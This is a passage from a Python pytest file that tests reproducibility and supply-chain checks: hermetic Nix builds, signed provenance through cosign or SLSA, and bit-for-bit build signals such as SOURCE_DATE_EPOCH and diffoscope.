        assert "Strong hermeticity signal" in result.message

    def test_nix_signal_still_fires_when_re0102_passed(self, tmp_path: Path) -> None:
        """HS-7: the unchanged case."""
        repo = self._repo(
            tmp_path,
            {
                "flake.nix": "{ outputs = {}; }",
                ".github/workflows/ci.yml": "steps:\n  - run: nix build .#default\n",
            },
        )
        ctx = make_ctx(repo, dependency_results={"RE-01.02": "PASS"})
        result = repro_hermetic_build_handler({}, ctx)
        assert result.status == HandlerResultStatus.PASS
        assert "Nix flake build in CI" in result.message

    def test_nix_signal_withheld_says_why(self, tmp_path: Path) -> None:
        """HS-8 / SC-010. The FR-010 propagation.

        A repo with a flake and an unpinned Dockerfile loses a hermeticity PASS
        without its flake changing. That is intended, but the operator must be
        able to tell the signal was withheld because of RE-01.02 rather than
        because the flake stopped being found.
        """
        repo = self._repo(
            tmp_path,
            {
                "flake.nix": "{ outputs = {}; }",
                "Dockerfile": "FROM alpine:latest\n",
                ".github/workflows/ci.yml": "steps:\n  - run: nix build .#default\n",
            },
        )
        ctx = make_ctx(repo, dependency_results={"RE-01.02": "WARN"})
        result = repro_hermetic_build_handler({}, ctx)
        assert result.status != HandlerResultStatus.PASS
        assert "RE-01.02" in result.message
        assert "BuildEnvDeclared" in result.message

    def test_propagation_end_to_end(self, tmp_path: Path) -> None:
        """SC-010: RE-01.02 does not pass, and RE-02.01 loses the signal."""
        repo = self._repo(
            tmp_path,
            {
                "flake.nix": "{ outputs = {}; }",
                "Dockerfile": "FROM alpine:latest\n",
                ".github/workflows/ci.yml": "steps:\n  - run: nix build .#default\n",
            },
        )
        env = repro_build_env_declared_handler({}, make_ctx(repo))
        assert env.status == HandlerResultStatus.PASS, (
            "a flake outranks an unpinned Dockerfile, so RE-01.02 still passes here"
        )

        # Without the flake, the unpinned Dockerfile governs and the chain breaks.
        (repo / "flake.nix").unlink()
        env = repro_build_env_declared_handler({}, make_ctx(repo))
        assert env.status == HandlerResultStatus.INCONCLUSIVE
        hermetic = repro_hermetic_build_handler(
            {}, make_ctx(repo, dependency_results={"RE-01.02": env.status.value.upper()})
        )
        assert hermetic.status != HandlerResultStatus.PASS


class TestProvenanceExists:
    """Tests for repro_provenance_exists_handler()."""

    def test_inconclusive_with_no_workflows(self, tmp_path: Path) -> None:
        result = repro_provenance_exists_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE

    def test_pass_with_cosign_in_workflow(self, tmp_path: Path) -> None:
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "release.yml").write_text("steps:\n  - uses: sigstore/cosign")
        result = repro_provenance_exists_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS

    def test_pass_with_slsa_generator(self, tmp_path: Path) -> None:
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "release.yml").write_text("steps:\n  - uses: slsa-framework/slsa-github-generator")
        result = repro_provenance_exists_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS


class TestBitForBit:
    """Tests for repro_bit_for_bit_handler()."""

    def test_inconclusive_with_no_workflows(self, tmp_path: Path) -> None:
        result = repro_bit_for_bit_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE

    HASH_SIGNALS = ("SOURCE_DATE_EPOCH", "reprotest", "diffoscope")

    def test_signal_with_source_date_epoch_is_evidence(self, tmp_path: Path) -> None:
        """Feature 038 (#445). This asserted PASS until 2026-09.

        One occurrence of an environment variable name in one workflow used to
        produce a dispositive PASS on "Build output is identical across
        independent builds". Nothing was built; nothing was compared.

        Feature 044 (FR-010, FR-011): INCONCLUSIVE, was WARN. Under the `{fail}`
        ceiling a WARN concludes the control, so the signal would never reach
        the later steps; INCONCLUSIVE carries it to them as evidence.
        """
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("env:\n  SOURCE_DATE_EPOCH: 0")
        result = repro_bit_for_bit_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert result.evidence["reproducibility_signals"] == ["ci.yml: SOURCE_DATE_EPOCH"]

    def test_signal_message_names_signal_and_the_gap(self, tmp_path: Path) -> None:
        """SC-001, FR-012: "no evidence" and "promising but unverified" must be
        distinguishable from the message alone."""
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("env:\n  SOURCE_DATE_EPOCH: 0")
        result = repro_bit_for_bit_handler({}, make_ctx(tmp_path))
        assert "SOURCE_DATE_EPOCH" in result.message
        assert "not verified" in result.message

    @pytest.mark.parametrize("signal", ["reprotest", "diffoscope"])
    def test_other_signals_are_evidence_the_same_way(self, tmp_path: Path, signal: str) -> None:
        """Feature 044 (FR-010, FR-011): INCONCLUSIVE, was WARN."""
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text(f"steps:\n  - run: {signal} ./build.sh\n")
        result = repro_bit_for_bit_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert signal in result.message

    def test_date_macro_not_flagged(self, tmp_path: Path) -> None:
        """__DATE__ is a C-source macro, not a workflow signal; a workflow-only
        scan must not FAIL on it. With no positive signal present the result is
        INCONCLUSIVE (manual verification), never a false FAIL."""
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("steps:\n  - run: echo __DATE__")
        result = repro_bit_for_bit_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
